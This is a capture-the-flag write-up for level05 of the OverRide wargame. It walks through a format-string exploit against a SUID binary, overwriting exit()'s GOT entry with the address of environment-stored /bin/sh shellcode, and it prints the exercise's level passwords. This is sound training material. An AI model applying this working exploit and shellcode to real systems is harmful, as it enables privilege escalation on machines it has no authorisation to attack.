# Project Global instructions
## log with SSH on localhost or IP shown on network (routed to 4242 in QEMU)
```bash
ssh level05@127.0.0.1 -p 42420
```

> Once logged-in, you will have to find a way to read the ".pass" file with the "level0X" user account of the next level (X = number of next level).  
This ".pass" file is located at the home root of each (level00 exclu) user.

***********************************

## LOGIN
Login: level05  
password : 3v8QLcN5SAhPaZZfEasfmXdwyR59ktDEMAwHF3aN

## Check the home directory and permissions
```bash
level05@OverRide:~$ ls -l
total 8
-rwsr-s---+ 1 level06 users 5176 Sep 10  2016 level05
```
> We have an executable file level05 with the SUID bit set, owned by level06.

## Try to run the executable
```bash
level05@OverRide:~$ ./level05
^C
level05@OverRide:~$ ./level05 1 2 3 4 5 6
^C
```
The program seems to run indefinitely without any output or prompt.

## Check the file type
```bash
level05@OverRide:~$ file level05
level05: setuid setgid ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked (uses shared libs), for GNU/Linux 2.6.24, BuildID[sha1]=0x1a9c02d3aeffff53ee0aa8c7730cbcb1ab34270e, not stripped
```
it’s a 32-bit ELF executable

## Decompile the executable with Ghidra software or online Decompiler Explorer (https://dogbolt.org)
- Open the executable in Ghidra, we need to import locally the executable.
```bash
❯ scp -P 42420 level05@127.0.0.1:level05 .
level05 100% 5176     1.1MB/s   00:00
```
- Analyze the file in Ghidra (or review the provided source.c).  
- Check the decompiled code (or provided source from angr on dogbolt.org).

In the code but we have
```c
    fgets(&v1, 100, __bss_start);
/* ... */
    printf(&v1);
	exit(0); /* do not return */
```
which means that the input of 99 bytes is read from the standard input, and we can control the content of `v1`.

we can test this code logic :
```bash
level05@OverRide:~$ ./level05
Aa0Aa1Aa2Aa3Aa4Aa5Aa6Aa7Aa8Aa9Ab0Ab1Ab2Ab3Ab4Ab5Ab6Ab7Ab8Ab9Ac0Ac1Ac2Ac3Ac4Ac5Ac6Ac7Ac8Ac9Ad0Ad1Ad2ENDOFFRAME
aa0aa1aa2aa3aa4aa5aa6aa7aa8aa9ab0ab1ab2ab3ab4ab5ab6ab7ab8ab9ac0ac1ac2ac3ac4ac5ac6ac7ac8ac9ad0ad1ad2level05@OverRide:~$
```
We can see that the program is reading input and printing 99 bytes back in lowercase, and calling exit(0) but it does not seem to do anything else.

## Find the exploit
We can find the `exit()` address called after the `printf()` and overwrite it with the address of `/bin/sh` function, which is used to execute shell commands.

### Check the exit address of GOT
```bash
level05@OverRide:~$ objdump -R ./level05 | grep exit
080497e0 R_386_JUMP_SLOT   exit
```
We have to replace this address 0x080497e0 from the GOT (Global Offset Table) with the SHELLCODE address.

### Get the Offset
```bash
level05@OverRide:~$ python -c 'print "aaaa" + " | %x" * 14' | ./level05
aaaa | 64 | f7fcfac0 | 0 | 0 | 0 | 0 | ffffffff | ffffd744 | f7fdb000 | 61616161 | 25207c20 | 207c2078 | 7c207825 | 20782520
```
We can see that the offset of aaaa for the printf is at the offset %10$x we can use this to overwrite the GOT entry for `exit()` with a `/bin/sh`.  
We can use `%hhn` to write the address of `SHELLCODE` in the GOT entry for `exit()`.

## Create the exploit
We have to use a little NOP sled to ensure that the shellcode is executed correctly, and then we will write the address of the shellcode in the GOT entry for `exit()`.  
(I tried without the NOP sled, but it did not work, so I added it to align the shellcode execution.)

``` bash
level05@OverRide:~$ env -i SHELLCODE="$(python -c "print '\x90' * 16 + '\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80'")" gdb -q ./level05
Reading symbols from /home/users/level05/level05...(no debugging symbols found)...done.
(gdb) break main
Breakpoint 1 at 0x8048449
(gdb) r
Starting program: /home/users/level05/level05

Breakpoint 1, 0x08048449 in main ()
(gdb) x/s *((char**)environ)
0xffffdf7d:	 "COLUMNS=212"
(gdb) x/s *((char**)environ + 1)
0xffffdf89:	 "PWD=/home/users/level05"
(gdb) x/s *((char**)environ + 2)
0xffffdfa1:	 "LINES=61"
(gdb) x/s *((char**)environ + 3)
0xffffdfaa:	 "SHELLCODE=\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\220\061\300Ph//shh/bin\211\343\211\301\211\302\260\v\315\200"
(gdb) x/48xb 0xffffdfaa
0xffffdfaa:	0x53	0x48	0x45	0x4c	0x4c	0x43	0x4f	0x44
0xffffdfb2:	0x45	0x3d	0x90	0x90	0x90	0x90	0x90	0x90
0xffffdfba:	0x90	0x90	0x90	0x90	0x90	0x90	0x90	0x90
0xffffdfc2:	0x90	0x90	0x31	0xc0	0x50	0x68	0x2f	0x2f
0xffffdfca:	0x73	0x68	0x68	0x2f	0x62	0x69	0x6e	0x89
0xffffdfd2:	0xe3	0x89	0xc1	0x89	0xc2	0xb0	0x0b	0xcd
```
We can see that the environment variable `SHELLCODE` is set with the shellcode to execute `/bin/sh` at the address `0xffffdfc4`, but we can begin to an aligned address, so we will use `0xffffdfc2` as the aligned address as it is beginning with a `NOP_SLED` there is no problem to execute the shellcode.

*Addresses :*
* GOT exit = 0x080497e0
* SHELLCODE = 0xffffdfc2

```bash
level05@OverRide:~$ python -c "
import struct

nop_sled = '\x90' * 16                      # 16 bytes NOP sled
shellcode = '\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80'

shellcode_addr = 0xffffdfc2
got_exit = 0x080497e0

LSB = shellcode_addr & 0xffff
MSB = (shellcode_addr >> 16) & 0xffff
pad1 = LSB - 8                              # remove shellcode_addr offset, and calculate padding size
pad2 = MSB - LSB

payload = struct.pack('<I', got_exit)       # Address of exit in GOT packed in little-endian format
payload += struct.pack('<I', got_exit + 2)  # Address of exit + 2 in GOT packed in little-endian format
payload += '%%%dd%%10\$hn%%%dd%%11\$hn' % (pad1, pad2) 	# Format string to write the address of shellcode in GOT entry for exit

with open('/tmp/exploit_level05', 'wb') as f:
    f.write(payload)

print('Exploit generated : /tmp/exploit_level05')
print('Shellcode address : 0x%x (aligned)' % shellcode_addr)
print('Sizes of pad1 = %d, pad2 = %d' % (pad1, pad2))
"
Exploit generated : /tmp/exploit_level05
Shellcode address : 0xffffdfc2 (aligned)
Sizes of pad1 = 57274, pad2 = 8253
```

### Run the exploit
```bash
(cat /tmp/exploit_level05; cat) | env -i SHELLCODE="$(python -c "print '\x90' * 16 + '\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x89\xc1\x89\xc2\xb0\x0b\xcd\x80'")" ./level05
<...>
         -134415680
whoami
level06
pwd
/home/users/level05
cd ../level06
cat .pass
h4GtNnaMs2kZFN92ymTr2DcJHAzMfzLW25Ep59mq
```

# Access level06
```bash
level05@OverRide:~$ su level06
Password:
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      FILE
Partial RELRO   Canary found      NX enabled    No PIE          No RPATH   No RUNPATH   /home/users/level06/level06
```
